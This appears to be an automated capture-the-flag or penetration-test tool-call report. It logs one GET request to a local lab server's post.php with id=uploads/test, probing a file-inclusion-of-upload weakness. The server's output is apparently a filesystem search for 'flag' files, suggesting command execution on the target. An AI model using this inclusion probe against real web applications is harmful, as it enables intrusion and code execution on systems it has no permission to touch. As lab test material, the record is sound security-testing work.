# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-5
- **Identifier**: indirect_include_upload
- **Call ID**: 3KZrifCrexaVfoXP6bV9bvAwiTv

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: flag
method: GET
query-params: id=uploads/test
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32811/post.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32811/post.php)
[info] request packet (196 bytes):
GET /post.php?id=uploads%2Ftest HTTP/1.1
Host: 127.0.0.1:32811
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32811 is open
[info] dns: 303ns, connect: 199.319µs, server: 273.375981ms, total: 590.306865ms
[info] response: HTTP/1.1 200 OK (body size: 8473)
[info] request packet [size:196] saved to /home/djx/yakit-projects/temp/http-request-1390187076.txt
[info] response packet [size:8335] saved to /home/djx/yakit-projects/temp/http-response-2635460990.txt
[info] response packet too large (8335 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: flag
[info] keyword match:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 8136
   8 | 
   9 > /sys/devices/platform/serial8250/tty/ttyS15/flags
                                                    ^~~~
  10 | /sys/devices/platform/serial8250/tty/ttyS6/flags
  11 | /sys/devices/platform/serial8250/tty/ttyS23/flags
  12 | /sys/devices/platform/serial8250/tty/ttyS13/flags

[info] keyword match:
   7 | Content-Length: 8136
   8 | 
   9 | /sys/devices/platform/serial8250/tty/ttyS15/flags
  10 > /sys/devices/platform/serial8250/tty/ttyS6/flags
                                                   ^~~~
  11 | /sys/devices/platform/serial8250/tty/ttyS23/flags
  12 | /sys/devices/platform/serial8250/tty/ttyS13/flags
  13 | /sys/devices/platform/serial8250/tty/ttyS31/flags

[info] keyword match:
   8 | 
   9 | /sys/devices/platform/serial8250/tty/ttyS15/flags
  10 | /sys/devices/platform/serial8250/tty/ttyS6/flags
  11 > /sys/devices/platform/serial8250/tty/ttyS23/flags
                                                    ^~~~
  12 | /sys/devices/platform/serial8250/tty/ttyS13/flags
  13 | /sys/devices/platform/serial8250/tty/ttyS31/flags
  14 | /sys/devices/platform/serial8250/tty/ttyS4/flags

[info] keyword match:
   9 | /sys/devices/platform/serial8250/tty/ttyS15/flags
  10 | /sys/devices/platform/serial8250/tty/ttyS6/flags
  11 | /sys/devices/platform/serial8250/tty/ttyS23/flags
  12 > /sys/devices/platform/serial8250/tty/ttyS13/flags
                                                    ^~~~
  13 | /sys/devices/platform/serial8250/tty/ttyS31/flags
  14 | /sys/devices/platform/serial8250/tty/ttyS4/flags
  15 | /sys/devices/platform/serial8250/tty/ttyS21/flags

[info] keyword match:
  10 | /sys/devices/platform/serial8250/tty/ttyS6/flags
  11 | /sys/devices/platform/serial8250/tty/ttyS23/flags
  12 | /sys/devices/platform/serial8250/tty/ttyS13/flags
  13 > /sys/devices/platform/serial8250/tty/ttyS31/flags
                                                    ^~~~
  14 | /sys/devices/platform/serial8250/tty/ttyS4/flags
  15 | /sys/devices/platform/serial8250/tty/ttyS21/flags
  16 | /sys/devices/platform/serial8250/tty/ttyS11/flags

[info] keyword match:
  11 | /sys/devices/platform/serial8250/tty/ttyS23/flags
  12 | /sys/devices/platform/serial8250/tty/ttyS13/flags
  13 | /sys/devices/platform/serial8250/tty/ttyS31/flags
  14 > /sys/devices/platform/serial8250/tty/ttyS4/flags
                                                   ^~~~
  15 | /sys/devices/platform/serial8250/tty/ttyS21/flags
  16 | /sys/devices/platform/serial8250/tty/ttyS11/flags
  17 | /sys/devices/platform/serial8250/tty/ttyS2/flags

[info] keyword match:
  12 | /sys/devices/platform/serial8250/tty/ttyS13/flags
  13 | /sys/devices/platform/serial8250/tty/ttyS31/flags
  14 | /sys/devices/platform/serial8250/tty/ttyS4/flags
  15 > /sys/devices/platform/serial8250/tty/ttyS21/flags
                                                    ^~~~
  16 | /sys/devices/platform/serial8250/tty/ttyS11/flags
  17 | /sys/devices/platform/serial8250/tty/ttyS2/flags
  18 | /sys/devices/platform/serial8250/tty/ttyS28/flags

[info] keyword match:
  13 | /sys/devices/platform/serial8250/tty/ttyS31/flags
  14 | /sys/devices/platform/serial8250/tty/ttyS4/flags
  15 | /sys/devices/platform/serial8250/tty/ttyS21/flags
  16 > /sys/devices/platform/serial8250/tty/ttyS11/flags
                                                    ^~~~
  17 | /sys/devices/platform/serial8250/tty/ttyS2/flags
  18 | /sys/devices/platform/serial8250/tty/ttyS28/flags
  19 | /sys/devices/platform/serial8250/tty/ttyS0/flags

[info] keyword match:
  14 | /sys/devices/platform/serial8250/tty/ttyS4/flags
  15 | /sys/devices/platform/serial8250/tty/ttyS21/flags
  16 | /sys/devices/platform/serial8250/tty/ttyS11/flags
  17 > /sys/devices/platform/serial8250/tty/ttyS2/flags
                                                   ^~~~
  18 | /sys/devices/platform/serial8250/tty/ttyS28/flags
  19 | /sys/devices/platform/serial8250/tty/ttyS0/flags
  20 | /sys/devices/platform/serial8250/tty/ttyS18/flags

[info] keyword match:
  15 | /sys/devices/platform/serial8250/tty/ttyS21/flags
  16 | /sys/devices/platform/serial8250/tty/ttyS11/flags
  17 | /sys/devices/platform/serial8250/tty/ttyS2/flags
  18 > /sys/devices/platform/serial8250/tty/ttyS28/flags
                                                    ^~~~
  19 | /sys/devices/platform/serial8250/tty/ttyS0/flags
  20 | /sys/devices/platform/serial8250/tty/ttyS18/flags
  21 | /sys/devices/platform/serial8250/tty/ttyS9/flags

[info] keyword match:
  16 | /sys/devices/platform/serial8250/tty/ttyS11/flags
  17 | /sys/devices/platform/serial8250/tty/ttyS2/flags
  18 | /sys/devices/platform/serial8250/tty/ttyS28/flags
  19 > /sys/devices/platform/serial8250/tty/ttyS0/flags
                                                   ^~~~
  20 | /sys/devices/platform/serial8250/tty/ttyS18/flags
  21 | /sys/devices/platform/serial8250/tty/ttyS9/flags
  22 | /sys/devices/platform/serial8250/tty/ttyS26/flags

[info] keyword match:
  17 | /sys/devices/platform/serial8250/tty/ttyS2/flags
  18 | /sys/devices/platform/serial8250/tty/ttyS28/flags
  19 | /sys/devices/platform/serial8250/tty/ttyS0/flags
  20 > /sys/devices/platform/serial8250/tty/ttyS18/flags
                                                    ^~~~
  21 | /sys/devices/platform/serial8250/tty/ttyS9/flags
  22 | /sys/devices/platform/serial8250/tty/ttyS26/flags
  23 | /sys/devices/platform/serial8250/tty/ttyS16/flags

[info] keyword match:
  18 | /sys/devices/platform/serial8250/tty/ttyS28/flags
  19 | /sys/devices/platform/serial8250/tty/ttyS0/flags
  20 | /sys/devices/platform/serial8250/tty/ttyS18/flags
  21 > /sys/devices/platform/serial8250/tty/ttyS9/flags
                                                   ^~~~
  22 | /sys/devices/platform/serial8250/tty/ttyS26/flags
  23 | /sys/devices/platform/serial8250/tty/ttyS16/flags
  24 | /sys/devices/platform/serial8250/tty/ttyS7/flags

[info] keyword match:
  19 | /sys/devices/platform/serial8250/tty/ttyS0/flags
  20 | /sys/devices/platform/serial8250/tty/ttyS18/flags
  21 | /sys/devices/platform/serial8250/tty/ttyS9/flags
  22 > /sys/devices/platform/serial8250/tty/ttyS26/flags
                                                    ^~~~
  23 | /sys/devices/platform/serial8250/tty/ttyS16/flags
  24 | /sys/devices/platform/serial8250/tty/ttyS7/flags
  25 | /sys/devices/platform/serial8250/tty/ttyS24/flags

[info] keyword match:
  20 | /sys/devices/platform/serial8250/tty/ttyS18/flags
  21 | /sys/devices/platform/serial8250/tty/ttyS9/flags
  22 | /sys/devices/platform/serial8250/tty/ttyS26/flags
  23 > /sys/devices/platform/serial8250/tty/ttyS16/flags
                                                    ^~~~
  24 | /sys/devices/platform/serial8250/tty/ttyS7/flags
  25 | /sys/devices/platform/serial8250/tty/ttyS24/flags
  26 | /sys/devices/platform/serial8250/tty/ttyS14/flags

[info] keyword match:
  21 | /sys/devices/platform/serial8250/tty/ttyS9/flags
  22 | /sys/devices/platform/serial8250/tty/ttyS26/flags
  23 | /sys/devices/platform/serial8250/tty/ttyS16/flags
  24 > /sys/devices/platform/serial8250/tty/ttyS7/flags
                                                   ^~~~
  25 | /sys/devices/platform/serial8250/tty/ttyS24/flags
  26 | /sys/devices/platform/serial8250/tty/ttyS14/flags
  27 | /sys/devices/platform/serial8250/tty/ttyS5/flags

[info] keyword match:
  22 | /sys/devices/platform/serial8250/tty/ttyS26/flags
  23 | /sys/devices/platform/serial8250/tty/ttyS16/flags
  24 | /sys/devices/platform/serial8250/tty/ttyS7/flags
  25 > /sys/devices/platform/serial8250/tty/ttyS24/flags
                                                    ^~~~
  26 | /sys/devices/platform/serial8250/tty/ttyS14/flags
  27 | /sys/devices/platform/serial8250/tty/ttyS5/flags
  28 | /sys/devices/platform/serial8250/tty/ttyS22/flags

[info] keyword match:
  23 | /sys/devices/platform/serial8250/tty/ttyS16/flags
  24 | /sys/devices/platform/serial8250/tty/ttyS7/flags
  25 | /sys/devices/platform/serial8250/tty/ttyS24/flags
  26 > /sys/devices/platform/serial8250/tty/ttyS14/flags
                                                    ^~~~
  27 | /sys/devices/platform/serial8250/tty/ttyS5/flags
  28 | /sys/devices/platform/serial8250/tty/ttyS22/flags
  29 | /sys/devices/platform/serial8250/tty/ttyS12/flags

[info] keyword match:
  24 | /sys/devices/platform/serial8250/tty/ttyS7/flags
  25 | /sys/devices/platform/serial8250/tty/ttyS24/flags
  26 | /sys/devices/platform/serial8250/tty/ttyS14/flags
  27 > /sys/devices/platform/serial8250/tty/ttyS5/flags
                                                   ^~~~
  28 | /sys/devices/platform/serial8250/tty/ttyS22/flags
  29 | /sys/devices/platform/serial8250/tty/ttyS12/flags
  30 | /sys/devices/platform/serial8250/tty/ttyS30/flags

[info] keyword match:
  25 | /sys/devices/platform/serial8250/tty/ttyS24/flags
  26 | /sys/devices/platform/serial8250/tty/ttyS14/flags
  27 | /sys/devices/platform/serial8250/tty/ttyS5/flags
  28 > /sys/devices/platform/serial8250/tty/ttyS22/flags
                                                    ^~~~
  29 | /sys/devices/platform/serial8250/tty/ttyS12/flags
  30 | /sys/devices/platform/serial8250/tty/ttyS30/flags
  31 | /sys/devices/platform/serial8250/tty/ttyS3/flags

[info] keyword match:
  26 | /sys/devices/platform/serial8250/tty/ttyS14/flags
  27 | /sys/devices/platform/serial8250/tty/ttyS5/flags
  28 | /sys/devices/platform/serial8250/tty/ttyS22/flags
  29 > /sys/devices/platform/serial8250/tty/ttyS12/flags
                                                    ^~~~
  30 | /sys/devices/platform/serial8250/tty/ttyS30/flags
  31 | /sys/devices/platform/serial8250/tty/ttyS3/flags
  32 | /sys/devices/platform/serial8250/tty/ttyS20/flags

[info] keyword match:
  27 | /sys/devices/platform/serial8250/tty/ttyS5/flags
  28 | /sys/devices/platform/serial8250/tty/ttyS22/flags
  29 | /sys/devices/platform/serial8250/tty/ttyS12/flags
  30 > /sys/devices/platform/serial8250/tty/ttyS30/flags
                                                    ^~~~
  31 | /sys/devices/platform/serial8250/tty/ttyS3/flags
  32 | /sys/devices/platform/serial8250/tty/ttyS20/flags
  33 | /sys/devices/platform/serial8250/tty/ttyS10/flags

[info] keyword match:
  28 | /sys/devices/platform/serial8250/tty/ttyS22/flags
  29 | /sys/devices/platform/serial8250/tty/ttyS12/flags
  30 | /sys/devices/platform/serial8250/tty/ttyS30/flags
  31 > /sys/devices/platform/serial8250/tty/ttyS3/flags
                                                   ^~~~
  32 | /sys/devices/platform/serial8250/tty/ttyS20/flags
  33 | /sys/devices/platform/serial8250/tty/ttyS10/flags
  34 | /sys/devices/platform/serial8250/tty/ttyS29/flags

[info] keyword match:
  29 | /sys/devices/platform/serial8250/tty/ttyS12/flags
  30 | /sys/devices/platform/serial8250/tty/ttyS30/flags
  31 | /sys/devices/platform/serial8250/tty/ttyS3/flags
  32 > /sys/devices/platform/serial8250/tty/ttyS20/flags
                                                    ^~~~
  33 | /sys/devices/platform/serial8250/tty/ttyS10/flags
  34 | /sys/devices/platform/serial8250/tty/ttyS29/flags
  35 | /sys/devices/platform/serial8250/tty/ttyS1/flags

[info] keyword match:
  30 | /sys/devices/platform/serial8250/tty/ttyS30/flags
  31 | /sys/devices/platform/serial8250/tty/ttyS3/flags
  32 | /sys/devices/platform/serial8250/tty/ttyS20/flags
  33 > /sys/devices/platform/serial8250/tty/ttyS10/flags
                                                    ^~~~
  34 | /sys/devices/platform/serial8250/tty/ttyS29/flags
  35 | /sys/devices/platform/serial8250/tty/ttyS1/flags
  36 | /sys/devices/platform/serial8250/tty/ttyS19/flags

[info] keyword match:
  31 | /sys/devices/platform/serial8250/tty/ttyS3/flags
  32 | /sys/devices/platform/serial8250/tty/ttyS20/flags
  33 | /sys/devices/platform/serial8250/tty/ttyS10/flags
  34 > /sys/devices/platform/serial8250/tty/ttyS29/flags
                                                    ^~~~
  35 | /sys/devices/platform/serial8250/tty/ttyS1/flags
  36 | /sys/devices/platform/serial8250/tty/ttyS19/flags
  37 | /sys/devices/platform/serial8250/tty/ttyS27/flags

[info] keyword match:
  32 | /sys/devices/platform/serial8250/tty/ttyS20/flags
  33 | /sys/devices/platform/serial8250/tty/ttyS10/flags
  34 | /sys/devices/platform/serial8250/tty/ttyS29/flags
  35 > /sys/devices/platform/serial8250/tty/ttyS1/flags
                                                   ^~~~
  36 | /sys/devices/platform/serial8250/tty/ttyS19/flags
  37 | /sys/devices/platform/serial8250/tty/ttyS27/flags
  38 | /sys/devices/platform/serial8250/tty/ttyS17/flags

[info] keyword match:
  33 | /sys/devices/platform/serial8250/tty/ttyS10/flags
  34 | /sys/devices/platform/serial8250/tty/ttyS29/flags
  35 | /sys/devices/platform/serial8250/tty/ttyS1/flags
  36 > /sys/devices/platform/serial8250/tty/ttyS19/flags
                                                    ^~~~
  37 | /sys/devices/platform/serial8250/tty/ttyS27/flags
  38 | /sys/devices/platform/serial8250/tty/ttyS17/flags
  39 | /sys/devices/platform/serial8250/tty/ttyS8/flags

[info] keyword match:
  34 | /sys/devices/platform/serial8250/tty/ttyS29/flags
  35 | /sys/devices/platform/serial8250/tty/ttyS1/flags
  36 | /sys/devices/platform/serial8250/tty/ttyS19/flags
  37 > /sys/devices/platform/serial8250/tty/ttyS27/flags
                                                    ^~~~
  38 | /sys/devices/platform/serial8250/tty/ttyS17/flags
  39 | /sys/devices/platform/serial8250/tty/ttyS8/flags
  40 | /sys/devices/platform/serial8250/tty/ttyS25/flags

[info] keyword match:
  35 | /sys/devices/platform/serial8250/tty/ttyS1/flags
  36 | /sys/devices/platform/serial8250/tty/ttyS19/flags
  37 | /sys/devices/platform/serial8250/tty/ttyS27/flags
  38 > /sys/devices/platform/serial8250/tty/ttyS17/flags
                                                    ^~~~
  39 | /sys/devices/platform/serial8250/tty/ttyS8/flags
  40 | /sys/devices/platform/serial8250/tty/ttyS25/flags
  41 | /sys/devices/virtual/net/eth0/flags

[info] keyword match:
  36 | /sys/devices/platform/serial8250/tty/ttyS19/flags
  37 | /sys/devices/platform/serial8250/tty/ttyS27/flags
  38 | /sys/devices/platform/serial8250/tty/ttyS17/flags
  39 > /sys/devices/platform/serial8250/tty/ttyS8/flags
                                                   ^~~~
  40 | /sys/devices/platform/serial8250/tty/ttyS25/flags
  41 | /sys/devices/virtual/net/eth0/flags
  42 | /sys/devices/virtual/net/lo/flags

[info] keyword match:
  37 | /sys/devices/platform/serial8250/tty/ttyS27/flags
  38 | /sys/devices/platform/serial8250/tty/ttyS17/flags
  39 | /sys/devices/platform/serial8250/tty/ttyS8/flags
  40 > /sys/devices/platform/serial8250/tty/ttyS25/flags
                                                    ^~~~
  41 | /sys/devices/virtual/net/eth0/flags
  42 | /sys/devices/virtual/net/lo/flags
  43 | /sys/module/scsi_mod/parameters/default_dev_flags

[info] keyword match:
  38 | /sys/devices/platform/serial8250/tty/ttyS17/flags
  39 | /sys/devices/platform/serial8250/tty/ttyS8/flags
  40 | /sys/devices/platform/serial8250/tty/ttyS25/flags
  41 > /sys/devices/virtual/net/eth0/flags
                                      ^~~~
  42 | /sys/devices/virtual/net/lo/flags
  43 | /sys/module/scsi_mod/parameters/default_dev_flags
  44 | /proc/sys/kernel/acpi_video_flags

[info] keyword match:
  39 | /sys/devices/platform/serial8250/tty/ttyS8/flags
  40 | /sys/devices/platform/serial8250/tty/ttyS25/flags
  41 | /sys/devices/virtual/net/eth0/flags
  42 > /sys/devices/virtual/net/lo/flags
                                    ^~~~
  43 | /sys/module/scsi_mod/parameters/default_dev_flags
  44 | /proc/sys/kernel/acpi_video_flags
  45 | /proc/sys/net/ipv4/fib_notify_on_flag_change

[info] keyword match:
  40 | /sys/devices/platform/serial8250/tty/ttyS25/flags
  41 | /sys/devices/virtual/net/eth0/flags
  42 | /sys/devices/virtual/net/lo/flags
  43 > /sys/module/scsi_mod/parameters/default_dev_flags
                                                    ^~~~
  44 | /proc/sys/kernel/acpi_video_flags
  45 | /proc/sys/net/ipv4/fib_notify_on_flag_change
  46 | /proc/sys/net/ipv6/fib_notify_on_flag_change

[info] keyword match:
  41 | /sys/devices/virtual/net/eth0/flags
  42 | /sys/devices/virtual/net/lo/flags
  43 | /sys/module/scsi_mod/parameters/default_dev_flags
  44 > /proc/sys/kernel/acpi_video_flags
                                    ^~~~
  45 | /proc/sys/net/ipv4/fib_notify_on_flag_change
  46 | /proc/sys/net/ipv6/fib_notify_on_flag_change
  47 | /proc/kpageflags

[info] keyword match:
  42 | /sys/devices/virtual/net/lo/flags
  43 | /sys/module/scsi_mod/parameters/default_dev_flags
  44 | /proc/sys/kernel/acpi_video_flags
  45 > /proc/sys/net/ipv4/fib_notify_on_flag_change
                                         ^~~~~     
  46 | /proc/sys/net/ipv6/fib_notify_on_flag_change
  47 | /proc/kpageflags
  48 | /usr/bin/dpkg-buildflags

[info] keyword match:
  43 | /sys/module/scsi_mod/parameters/default_dev_flags
  44 | /proc/sys/kernel/acpi_video_flags
  45 | /proc/sys/net/ipv4/fib_notify_on_flag_change
  46 > /proc/sys/net/ipv6/fib_notify_on_flag_change
                                         ^~~~~     
  47 | /proc/kpageflags
  48 | /usr/bin/dpkg-buildflags
  49 | /usr/local/lib/php/build/ax_check_compile_flag.m4

[info] keyword match:
  44 | /proc/sys/kernel/acpi_video_flags
  45 | /proc/sys/net/ipv4/fib_notify_on_flag_change
  46 | /proc/sys/net/ipv6/fib_notify_on_flag_change
  47 > /proc/kpageflags
                   ^~~~
  48 | /usr/bin/dpkg-buildflags
  49 | /usr/local/lib/php/build/ax_check_compile_flag.m4
  50 | /usr/share/dpkg/buildflags.mk

[info] keyword match:
  45 | /proc/sys/net/ipv4/fib_notify_on_flag_change
  46 | /proc/sys/net/ipv6/fib_notify_on_flag_change
  47 | /proc/kpageflags
  48 > /usr/bin/dpkg-buildflags
                           ^~~~
  49 | /usr/local/lib/php/build/ax_check_compile_flag.m4
  50 | /usr/share/dpkg/buildflags.mk
  51 | /usr/include/x86_64-linux-gnu/asm/processor-flags.h

[info] keyword match:
  46 | /proc/sys/net/ipv6/fib_notify_on_flag_change
  47 | /proc/kpageflags
  48 | /usr/bin/dpkg-buildflags
  49 > /usr/local/lib/php/build/ax_check_compile_flag.m4
                                                  ^~~~~ 
  50 | /usr/share/dpkg/buildflags.mk
  51 | /usr/include/x86_64-linux-gnu/asm/processor-flags.h
  52 | /usr/include/x86_64-linux-gnu/bits/termios-c_cflag.h

[info] keyword match:
  47 | /proc/kpageflags
  48 | /usr/bin/dpkg-buildflags
  49 | /usr/local/lib/php/build/ax_check_compile_flag.m4
  50 > /usr/share/dpkg/buildflags.mk
                             ^~~~~  
  51 | /usr/include/x86_64-linux-gnu/asm/processor-flags.h
  52 | /usr/include/x86_64-linux-gnu/bits/termios-c_cflag.h
  53 | /usr/include/x86_64-linux-gnu/bits/termios-c_oflag.h

[info] keyword match:
  48 | /usr/bin/dpkg-buildflags
  49 | /usr/local/lib/php/build/ax_check_compile_flag.m4
  50 | /usr/share/dpkg/buildflags.mk
  51 > /usr/include/x86_64-linux-gnu/asm/processor-flags.h
                                                    ^~~~~ 
  52 | /usr/include/x86_64-linux-gnu/bits/termios-c_cflag.h
  53 | /usr/include/x86_64-linux-gnu/bits/termios-c_oflag.h
  54 | /usr/include/x86_64-linux-gnu/bits/termios-c_iflag.h

[info] keyword match:
  49 | /usr/local/lib/php/build/ax_check_compile_flag.m4
  50 | /usr/share/dpkg/buildflags.mk
  51 | /usr/include/x86_64-linux-gnu/asm/processor-flags.h
  52 > /usr/include/x86_64-linux-gnu/bits/termios-c_cflag.h
                                                      ^~~~~
  53 | /usr/include/x86_64-linux-gnu/bits/termios-c_oflag.h
  54 | /usr/include/x86_64-linux-gnu/bits/termios-c_iflag.h
  55 | /usr/include/x86_64-linux-gnu/bits/ss_flags.h

[info] keyword match:
  50 | /usr/share/dpkg/buildflags.mk
  51 | /usr/include/x86_64-linux-gnu/asm/processor-flags.h
  52 | /usr/include/x86_64-linux-gnu/bits/termios-c_cflag.h
  53 > /usr/include/x86_64-linux-gnu/bits/termios-c_oflag.h
                                                      ^~~~~
  54 | /usr/include/x86_64-linux-gnu/bits/termios-c_iflag.h
  55 | /usr/include/x86_64-linux-gnu/bits/ss_flags.h
  56 | /usr/include/x86_64-linux-gnu/bits/waitflags.h

[info] keyword match:
  51 | /usr/include/x86_64-linux-gnu/asm/processor-flags.h
  52 | /usr/include/x86_64-linux-gnu/bits/termios-c_cflag.h
  53 | /usr/include/x86_64-linux-gnu/bits/termios-c_oflag.h
  54 > /usr/include/x86_64-linux-gnu/bits/termios-c_iflag.h
                                                      ^~~~~
  55 | /usr/include/x86_64-linux-gnu/bits/ss_flags.h
  56 | /usr/include/x86_64-linux-gnu/bits/waitflags.h
  57 | /usr/include/x86_64-linux-gnu/bits/termios-c_lflag.h

[info] keyword match:
  52 | /usr/include/x86_64-linux-gnu/bits/termios-c_cflag.h
  53 | /usr/include/x86_64-linux-gnu/bits/termios-c_oflag.h
  54 | /usr/include/x86_64-linux-gnu/bits/termios-c_iflag.h
  55 > /usr/include/x86_64-linux-gnu/bits/ss_flags.h
                                              ^~~~~ 
  56 | /usr/include/x86_64-linux-gnu/bits/waitflags.h
  57 | /usr/include/x86_64-linux-gnu/bits/termios-c_lflag.h
  58 | /usr/include/x86_64-linux-gnu/bits/mman-map-flags-generic.h

[info] keyword match:
  53 | /usr/include/x86_64-linux-gnu/bits/termios-c_oflag.h
  54 | /usr/include/x86_64-linux-gnu/bits/termios-c_iflag.h
  55 | /usr/include/x86_64-linux-gnu/bits/ss_flags.h
  56 > /usr/include/x86_64-linux-gnu/bits/waitflags.h
                                               ^~~~~ 
  57 | /usr/include/x86_64-linux-gnu/bits/termios-c_lflag.h
  58 | /usr/include/x86_64-linux-gnu/bits/mman-map-flags-generic.h
  59 | /usr/include/linux/tty_flags.h

[info] keyword match:
  54 | /usr/include/x86_64-linux-gnu/bits/termios-c_iflag.h
  55 | /usr/include/x86_64-linux-gnu/bits/ss_flags.h
  56 | /usr/include/x86_64-linux-gnu/bits/waitflags.h
  57 > /usr/include/x86_64-linux-gnu/bits/termios-c_lflag.h
                                                      ^~~~~
  58 | /usr/include/x86_64-linux-gnu/bits/mman-map-flags-generic.h
  59 | /usr/include/linux/tty_flags.h
  60 | /usr/include/linux/kernel-page-flags.h

[info] keyword match:
  55 | /usr/include/x86_64-linux-gnu/bits/ss_flags.h
  56 | /usr/include/x86_64-linux-gnu/bits/waitflags.h
  57 | /usr/include/x86_64-linux-gnu/bits/termios-c_lflag.h
  58 > /usr/include/x86_64-linux-gnu/bits/mman-map-flags-generic.h
                                                    ^~~~~         
  59 | /usr/include/linux/tty_flags.h
  60 | /usr/include/linux/kernel-page-flags.h
  61 | /usr/lib/x86_64-linux-gnu/perl/5.32.1/bits/ss_flags.ph

[info] keyword match:
  56 | /usr/include/x86_64-linux-gnu/bits/waitflags.h
  57 | /usr/include/x86_64-linux-gnu/bits/termios-c_lflag.h
  58 | /usr/include/x86_64-linux-gnu/bits/mman-map-flags-generic.h
  59 > /usr/include/linux/tty_flags.h
                               ^~~~~ 
  60 | /usr/include/linux/kernel-page-flags.h
  61 | /usr/lib/x86_64-linux-gnu/perl/5.32.1/bits/ss_flags.ph
  62 | /usr/lib/x86_64-linux-gnu/perl/5.32.1/bits/waitflags.ph

[info] keyword match:
  57 | /usr/include/x86_64-linux-gnu/bits/termios-c_lflag.h
  58 | /usr/include/x86_64-linux-gnu/bits/mman-map-flags-generic.h
  59 | /usr/include/linux/tty_flags.h
  60 > /usr/include/linux/kernel-page-flags.h
                                       ^~~~~ 
  61 | /usr/lib/x86_64-linux-gnu/perl/5.32.1/bits/ss_flags.ph
  62 | /usr/lib/x86_64-linux-gnu/perl/5.32.1/bits/waitflags.ph
  63 | 

[info] keyword match:
  58 | /usr/include/x86_64-linux-gnu/bits/mman-map-flags-generic.h
  59 | /usr/include/linux/tty_flags.h
  60 | /usr/include/linux/kernel-page-flags.h
  61 > /usr/lib/x86_64-linux-gnu/perl/5.32.1/bits/ss_flags.ph
                                                      ^~~~~  
  62 | /usr/lib/x86_64-linux-gnu/perl/5.32.1/bits/waitflags.ph
  63 | 
  64 | <!DOCTYPE html>

[info] keyword match:
  59 | /usr/include/linux/tty_flags.h
  60 | /usr/include/linux/kernel-page-flags.h
  61 | /usr/lib/x86_64-linux-gnu/perl/5.32.1/bits/ss_flags.ph
  62 > /usr/lib/x86_64-linux-gnu/perl/5.32.1/bits/waitflags.ph
                                                       ^~~~~  
  63 | 
  64 | <!DOCTYPE html>
  65 | <html lang="en">

``````````

## STDERR

(empty)
